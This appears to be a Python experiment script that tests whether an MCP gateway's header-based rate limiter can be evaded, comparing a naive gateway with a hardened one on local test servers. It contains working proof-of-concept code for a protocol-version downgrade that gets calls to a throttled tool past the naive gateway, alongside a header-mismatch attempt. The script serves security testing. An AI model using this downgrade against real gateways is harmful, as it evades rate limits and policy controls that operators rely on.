"""
Experiment 4 -- can you get past a header-based rate limiter by lying about the
protocol version?

The gateway routes and rate-limits on Mcp-Name. That is safe only because
2026-07-28 servers MUST reject requests where the headers and the body disagree.
Earlier revisions had no such rule, and no Mcp-Name header at all.

The spec covers this in a Note on the Streamable HTTP page: intermediaries that
enforce policy on mirrored headers SHOULD verify that MCP-Protocol-Version
indicates a version requiring header-body validation, and SHOULD reject the
request otherwise rather than trusting unvalidated header values.

SHOULD, not MUST. So this is on the gateway operator, and it is the kind of
thing that gets skipped. Three attacks, against a naive and a hardened gateway.

Run: python3 -m experiments.exp4_header_trust
"""

import json
import sys

sys.path.insert(0, ".")
from common import client, gateway, origin, wire   # noqa: E402

EXPENSIVE = "fetch_metrics"


def build_gateway(hardened):
    origins = origin.start_origins(2, shared_store={}, hardened=hardened)
    g = gateway.start_gateway(gateway.GatewayConfig(
        [s.url for s in origins], variant="header", hardened=hardened,
        cache_enabled=False,
        # One expensive tool is throttled hard. Everything else is unlimited.
        tool_limits={EXPENSIVE: (2, 0.0)}))
    return origins, g


def attack_honest(c):
    """Baseline: ask for the throttled tool honestly, until the bucket empties."""
    allowed = 0
    for _ in range(6):
        status, _, _ = c.call("tools/call", {"name": EXPENSIVE,
                                            "arguments": {"tenant": "acme"}})
        if status == 200:
            allowed += 1
    return allowed


def attack_lie_in_header(c):
    """Claim a cheap tool in the header, call the expensive one in the body.

    A 2026-07-28 server MUST catch this and return -32020.
    """
    got_through = 0
    caught = 0
    for _ in range(6):
        headers, body = wire.build_request(
            "tools/call", {"name": EXPENSIVE, "arguments": {"tenant": "acme"}},
            input_schema=origin.SCHEMA_BY_NAME[EXPENSIVE])
        headers["mcp-name"] = "list_environments"      # the lie
        headers["x-demo-role"] = "operator"
        status, _, payload = c.raw_post(headers, body)
        code = ((payload or {}).get("error") or {}).get("code") if isinstance(payload, dict) else None
        if status == 200:
            got_through += 1
        elif code == wire.HEADER_MISMATCH:
            caught += 1
    return got_through, caught


def attack_downgrade(c):
    """The real shape of the attack.

    Step 1: connect legitimately as an OLD client. This is allowed -- servers are
            expected to keep serving 2025-11-25, and the Python v2 SDK answers
            both revisions from one endpoint by default.
    Step 2: send a legacy tools/call whose Mcp-Name header names a cheap tool
            while the body calls the expensive one.

    A 2025-11-25 server has no header/body validation rule, so it executes the
    body. The gateway already made its rate-limit decision from the header.
    """
    c.initialize()                       # legitimate legacy handshake
    if not c.session_id:
        return 0, 0, "no session issued"
    got_through = 0
    rejected = 0
    for _ in range(6):
        body = json.dumps({
            "jsonrpc": "2.0", "id": 1, "method": "tools/call",
            "params": {"name": EXPENSIVE, "arguments": {"tenant": "acme"}},
        }).encode()
        headers = {"content-type": "application/json",
                   "mcp-protocol-version": wire.PROTOCOL_2025,
                   "mcp-method": "tools/call",
                   "mcp-name": "list_environments",      # unvalidated in this era
                   "mcp-session-id": c.session_id,
                   "x-demo-role": "operator"}
        status, _, payload = c.raw_post(headers, body)
        executed = (isinstance(payload, dict)
                    and ((payload.get("result") or {}).get("structuredContent") or {})
                    .get("tool") == EXPENSIVE)
        if status == 200 and executed:
            got_through += 1
        else:
            rejected += 1
    return got_through, rejected, None


def report(label, hardened):
    origins, g = build_gateway(hardened)
    g.cfg.sticky = True          # arm 1 style affinity, needed for the legacy session
    c = client.Client(g.url, role="operator", auth="tok-attacker")
    c.tool_schemas.update(origin.SCHEMA_BY_NAME)

    honest = attack_honest(c)
    lied, caught = attack_lie_in_header(c)
    down, rejected, note = attack_downgrade(c)
    d, _, _, _ = g.stats.snapshot()

    print(f"\n{label}")
    print("-" * 74)
    print(f"  bucket for {EXPENSIVE!r}: capacity 2, no refill")
    print(f"  honest calls allowed through          : {honest} / 6   (expected 2)")
    print(f"  header lie -- reached the tool         : {lied} / 6")
    print(f"  header lie -- rejected with -32020     : {caught} / 6")
    print(f"  version downgrade -- EXECUTED the tool : {down} / 6"
          + (f"   [{note}]" if note else ""))
    print(f"  version downgrade -- rejected          : {rejected} / 6")
    print(f"  gateway rate_limited counter           : {d['rate_limited']}")
    print(f"  gateway rejected_version counter       : {d['rejected_version']}")
    for s in origins:
        s.shutdown()
    g.shutdown()
    return {"honest": honest, "lied": lied, "caught": caught,
            "down": down, "rejected": rejected}


def main():
    print("Experiment 4: is header-based policy trustworthy?")
    print("Gateway throttles one expensive tool by Mcp-Name. Origin validates headers.")
    naive = report("NAIVE GATEWAY  routes on headers, does not check protocol version", False)
    hard = report("HARDENED GATEWAY  rejects any version that does not guarantee validation", True)

    print("\nResult")
    print("-" * 74)
    print(f"  Lying in the header is useless: the origin catches it "
          f"({naive['caught']}/6 rejected with -32020).")
    print(f"  Declaring an older protocol version got {naive['down']}/6 calls to the "
          f"throttled tool past a naive gateway,")
    print(f"  versus {hard['down']}/6 past a hardened one. The rate limit was bypassed "
          f"without forging anything:")
    print("  the attacker simply claimed to be an older client, and older clients were")
    print("  never subject to header/body validation.")


if __name__ == "__main__":
    main()
